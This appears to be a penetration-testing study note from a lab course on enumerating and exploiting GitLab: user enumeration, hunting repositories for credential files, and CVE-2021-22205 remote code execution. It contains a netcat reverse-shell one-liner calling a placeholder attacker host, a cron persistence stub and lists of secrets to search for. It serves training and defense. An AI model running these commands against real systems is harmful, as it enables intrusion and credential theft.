```markdown
---
tags:
  - cpts
  - penetration-testing
  - gitlab-discovery-enumeration
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# GitLab Discovery & Enumeration

> **🎯 Objective:** Discover GitLab instances, enumerate version information, and extract sensitive data from repositories including credentials and configuration files.

## 📋 Overview

GitLab is a web-based Git repository hosting tool with wiki, issue tracking, and CI/CD capabilities. Often contains sensitive data, hardcoded credentials, SSH keys, and configuration files in public/internal repositories.

**Key Concepts:**
- Version enumeration
- User enumeration
- Repository mining
- Sensitive data extraction

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Add vHost to hosts file
echo "10.129.201.88 gitlab.inlanefreight.local" >> /etc/hosts

# Access GitLab instance
# URL: http://gitlab.inlanefreight.local
```

### Service-Specific Enumeration
```bash
# Standard GitLab indicators
- /users/sign_in (login page with GitLab logo)
- /explore (public projects page)
- /help (version info - requires auth)

# Username enumeration via registration
# Try common usernames: admin, root, administrator
# Error: "Username is already taken" = valid user

# Repository mining
- Browse public repos via `/explore`
- Search functionality for keywords
- File exploration for sensitive data
- Commit history review
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| User Enumeration via Registration Page Validation | Unauthorized access to valid usernames | High |
| CVE-2021-22205 - Authenticated RCE via ExifTool Metadata | Remote code execution on GitLab instance | Critical |

### Misconfiguration Checklist
- [ ] Self-registration enabled, allowing unauthorized users to create accounts
- [ ] Public repositories containing sensitive data
- [ ] Weak or default credentials in configuration files

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: User Enumeration via Registration Page Validation
```bash
# Download GitLab user enumeration script
searchsploit -m ruby/webapps/49821.sh

# Run user enumeration
./49821.sh --url http://gitlab.inlanefreight.local:8081 --userlist /opt/useful/SecLists/Usernames/cirt-default-usernames.txt | grep exists
```

### Attack Vector 2: CVE-2021-22205 - Authenticated RCE via ExifTool Metadata
```bash
# Download RCE exploit
searchsploit -m ruby/webapps/49951.py

# Start listener
nc -nvlp 9001

# Execute RCE (requires valid account: HTBAcademy:password123)
python3 49951.py -t http://gitlab.inlanefreight.local:8081 -u HTBAcademy -p password123 -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc PWNIP PWNPO >/tmp/f'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use RCE to escalate privileges
whoami
sudo -l
```

### Persistence & Lateral Movement
```bash
# Create cron job for persistence
crontab -e
@reboot /path/to/backdoor.sh
```

---

## 🗺️ Exam Mental Model

```text
GitLab Discovery -> Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] GitLab Rule of Thumb
> Always check both public repositories and try to register for internal access - many instances allow open registration revealing additional sensitive repositories.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| User Enumeration via Registration Page Validation | Monitor login attempts for common usernames | Disable self-registration or use CAPTCHAs |
| CVE-2021-22205 - Authenticated RCE via ExifTool Metadata | Enable WAF rules to block suspicious requests | Patch GitLab and apply security updates |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check both public repositories and try to register for internal access.
> 2. Look for sensitive data in configuration files, environment variables, and commit history.
> 3. Use automated scripts for user enumeration and exploit CVEs.

---

## 🔗 Related Topics

- [[GitLab Security]]
- [[Web Application Penetration Testing]]
- [[Version Control System Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: GitLab Enumeration
- [ ] CTF Challenge: GitLab RCE
- [ ] Reproduce exploit manually without tools
```